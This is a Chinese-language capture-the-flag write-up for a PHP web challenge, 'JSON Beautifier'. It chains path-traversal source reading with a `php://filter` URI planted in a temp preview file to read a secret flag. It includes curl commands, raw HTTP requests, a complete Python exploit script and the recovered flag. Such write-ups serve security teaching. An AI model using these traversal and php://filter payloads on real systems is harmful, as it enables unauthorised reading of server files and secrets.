# JSON Beautifier

## 题目概述

- 题目类型：Web
- 核心考点：源码读取 + 临时文件预览逻辑缺陷 + `php://filter` 文件读取

## 初始分析

首页提供了两个接口：

- `POST /api/beautify.php`
- `GET /api/preview.php?file=<name>`

题面提示“提交数据后会生成一个临时预览文件”，而 `robots.txt` 还额外暴露了 `/api/preview.php`。这类描述通常意味着：

1. 可以先生成临时文件
2. 再通过预览接口读取
3. 若预览逻辑对临时文件内容有额外处理，则可能形成二次利用

黑盒测试时发现：

- `preview.php?file=preview_xxx.tmp` 可以正常读取预览文件
- `preview.php?file=../../etc/passwd` 返回 `403`
- `preview.php?file=../index.html` 返回 `404`

这说明它并不是一个完全裸奔的任意文件读取，而是存在某种基于 `realpath` 的路径校验。

## 关键源码获取

通过目录穿越读取源码：

```text
/api/preview.php?file=../../var/www/html/src/api/preview.php
/api/preview.php?file=../../var/www/html/src/api/beautify.php
/api/preview.php?file=../../var/www/html/src/api/config.php
```

读到的核心配置如下：

```php
const APACHE_DOCROOT = '/var/www/html/src';

const TMP_DIR = '/tmp/json_preview';
const SRC_API_DIR = APACHE_DOCROOT . '/api';
const FLAG_PATH = '/secret/flag';
```

`preview.php` 的关键逻辑：

```php
$requested = TMP_DIR . '/' . $file;
$real = realpath($requested);

if (!startsWith($real, $tmpPrefix) && !startsWith($real, $srcPrefix)) {
    out(403, "Forbidden\n");
}

$content = file_get_contents($real);

$isTmp = startsWith($real, $tmpPrefix) && preg_match('/\.tmp$/', $real) === 1;
$line = trim((string)$content);

if ($isTmp) {
    $scheme = schemeOf($line);
    if ($scheme !== null) {
        $deny = ['http', 'https', 'ftp', 'ftps', 'phar', 'expect'];
        if (in_array($scheme, $deny, true)) {
            out(403, "Forbidden scheme\n");
        }

        $pos = stripos($line, 'resource=');
        if ($pos === false) {
            out(400, "Bad reference\n");
        }

        $resource = rawurldecode(substr($line, $pos + 9));
        if ($resource !== FLAG_PATH) {
            out(403, "Forbidden resource\n");
        }

        $data = @file_get_contents($line);
        echo $data;
        exit;
    }
}
```

`beautify.php` 的关键逻辑：

```php
if ($previewType === 'data_uri') {
    $prefix = 'data:text/plain;base64,';
    if (strpos($payload, $prefix) !== 0) {
        respond(400, ['error' => 'data_uri must start with: data:text/plain;base64,']);
    }
    $b64 = substr($payload, strlen($prefix));
    $decoded = base64_decode($b64, true);
    file_put_contents($tmpFile, $decoded, LOCK_EX);
}
```

## 漏洞分析

利用链分两步：

1. `beautify.php` 的 `data_uri` 模式允许我们把任意文本写入 `/tmp/json_preview/preview_xxx.tmp`
2. `preview.php` 在读取 `.tmp` 文件时，如果内容看起来像 `scheme://...`，就会把整行当成一个 URI 再次 `file_get_contents()`

虽然它禁止了：

- `http`
- `https`
- `ftp`
- `ftps`
- `phar`
- `expect`

但没有禁止 `php://filter`。

同时它还要求 URI 中必须存在：

```text
resource=/secret/flag
```

这正好可以构造：

```text
php://filter/read=convert.base64-encode/resource=/secret/flag
```

这样 `preview.php` 会主动去读取 `/secret/flag`，并以 base64 形式返回。

## 详细利用步骤

### 1. 生成恶意临时文件

写入的真实内容为：

```text
php://filter/read=convert.base64-encode/resource=/secret/flag
```

为了满足 `data_uri` 模式，需要先 base64 编码后再提交。

请求示例：

```http
POST /api/beautify.php HTTP/1.1
Host: 39.105.213.28:49102
Content-Type: application/json

{"data":"data:text/plain;base64,cGhwOi8vZmlsdGVyL3JlYWQ9Y29udmVydC5iYXNlNjQtZW5jb2RlL3Jlc291cmNlPS9zZWNyZXQvZmxhZw==","preview_type":"data_uri"}
```

服务返回：

```json
{"success":true,"preview_id":"preview_xxx","preview_file":"preview_xxx.tmp"}
```

### 2. 访问预览接口触发二次读取

```http
GET /api/preview.php?file=preview_xxx.tmp HTTP/1.1
Host: 39.105.213.28:49102
```

返回内容为：

```text
SVNDQ3tVVmJkNm5TUFkzV3ZFMjZmY1BzeTRWY2J9Cg==
```

### 3. Base64 解码

```text
ISCC{UVbd6nSPY3WvE26fcPsy4Vcb}
```

## 完整 Exploit

```python
import base64
import requests

BASE = "http://39.105.213.28:49102"

line = "php://filter/read=convert.base64-encode/resource=/secret/flag"
payload = {
    "data": "data:text/plain;base64," + base64.b64encode(line.encode()).decode(),
    "preview_type": "data_uri",
}

r = requests.post(f"{BASE}/api/beautify.php", json=payload, timeout=10)
r.raise_for_status()
obj = r.json()

preview_file = obj["preview_file"]
flag_b64 = requests.get(f"{BASE}/api/preview.php", params={"file": preview_file}, timeout=10).text.strip()
flag = base64.b64decode(flag_b64).decode().strip()

print(flag_b64)
print(flag)
```

## 关键命令

读取源码：

```bash
curl "http://39.105.213.28:49102/api/preview.php?file=../../var/www/html/src/api/preview.php"
curl "http://39.105.213.28:49102/api/preview.php?file=../../var/www/html/src/api/beautify.php"
curl "http://39.105.213.28:49102/api/preview.php?file=../../var/www/html/src/api/config.php"
```

写入恶意 `.tmp` 并读取 flag：

```bash
curl -X POST "http://39.105.213.28:49102/api/beautify.php" \
  -H "Content-Type: application/json" \
  --data "{\"data\":\"data:text/plain;base64,cGhwOi8vZmlsdGVyL3JlYWQ9Y29udmVydC5iYXNlNjQtZW5jb2RlL3Jlc291cmNlPS9zZWNyZXQvZmxhZw==\",\"preview_type\":\"data_uri\"}"
```

## Flag

```text
ISCC{UVbd6nSPY3WvE26fcPsy4Vcb}
```

## 总结与收获

这题的核心不是单纯目录穿越，而是两段逻辑拼接：

1. 通过 `data_uri` 写入可控的临时文件内容
2. 通过 `preview.php` 对 `.tmp` 文件做二次 `file_get_contents()`

开发者试图限制：

- 只能访问 `/tmp/json_preview` 和 `/var/www/html/src/api`
- 只能读取 `resource=/secret/flag`
- 禁止常见高危 scheme

但遗漏了 `php://filter`，导致可以在满足 `resource=/secret/flag` 校验的同时，用 base64 形式安全读取 flag。
